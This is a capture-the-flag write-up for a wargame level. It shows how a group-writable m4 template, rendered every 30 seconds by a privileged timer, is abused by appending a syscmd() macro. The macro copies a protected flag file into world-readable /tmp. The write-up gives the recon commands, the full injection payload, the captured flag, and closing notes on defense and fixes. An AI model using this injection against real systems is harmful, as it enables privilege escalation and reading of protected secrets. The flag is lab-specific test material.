# level04 — m4 template injection (`syscmd`)

## Flag
ne2searoevaevoem4ov4ar8ap

## TL;DR
A timer renders an m4 template as flag04 every 30s. The template file is
**group-writable** (group babel, which we're in), and m4 provides `syscmd()` /
`esyscmd()` macros that **run shell commands**. We inject a `syscmd()` into the
template and it executes as flag04.

## Recon — find the render job and the writable template
```sh
id                                           # we are in group babel
find / -user flag04 2>/dev/null | grep -v -e /proc -e /sys
cat /opt/snowcrash/level04/babel.sh          # core line: m4 .../template.m4 > output.conf
systemctl cat babel.service babel.timer      # runs every 30s, as flag04
ls -la /var/lib/babel/templates/             # template.m4 is -rw-rw-r-- root babel
```
`babel.sh` renders the template as flag04:
`m4 /var/lib/babel/templates/template.m4 > output.conf`

## The vulnerability
m4 is a macro processor, not a passive templating engine: the built-in macros
`syscmd()` and `esyscmd()` **execute shell commands** during expansion. The
template file is writable by group babel (our group), so we can inject a macro
call that m4 will run — with flag04's privileges.

## Exploit
Back up the template, then append a `syscmd()` that copies the flag
(the injected macro is also saved as `inject.m4` in this folder):
```sh
cp /var/lib/babel/templates/template.m4 /tmp/template.m4.orig

cat >> /var/lib/babel/templates/template.m4 << 'PAYLOAD'
syscmd(`cat /home/flag04/.flag > /tmp/flag04.txt; chmod 666 /tmp/flag04.txt')
PAYLOAD

sleep 35                                     # wait for the 30s timer
cat /tmp/flag04.txt
# -> ne2searoevaevoem4ov4ar8ap

# cleanup: restore the original template
cp /tmp/template.m4.orig /var/lib/babel/templates/template.m4
```
```sh
ssh level05@localhost -p 4242
```
Note m4 quoting: the backtick/quote pair `` `...' `` is m4's string quoting — it
keeps the command intact until the macro fires.

## Why it works
When the timer runs `babel.sh`, m4 expands our template as flag04. Reaching our
appended `syscmd(...)`, it shells out and runs the copy command with flag04's
rights, dropping the otherwise-unreadable flag into a world-readable file.

## Likely defense questions
- **Why append instead of overwrite?** Appending preserves the real template so
  the service keeps working; the injected macro still fires. We also back it up
  and restore it afterwards.
- **`syscmd` vs `esyscmd`?** Both run a shell command; `esyscmd` substitutes the
  command's **output** back into the document, `syscmd` just runs it. We only need
  the side effect, so `syscmd` is enough.
- **How did you know m4 can run commands?** From the m4 manual / GTFOBins: m4 is
  a known "lives-off-the-land" binary precisely because of `syscmd`/`esyscmd`.

## Security lesson & fix
Template/macro processors (m4, Jinja, ERB, …) frequently can execute code — here
via m4's `syscmd`/`esyscmd`. Never let an unprivileged user write a template that
a privileged process renders. Lock the template to root-only, and if untrusted
input must be templated, use a **sandboxed engine** with code-execution macros
disabled.
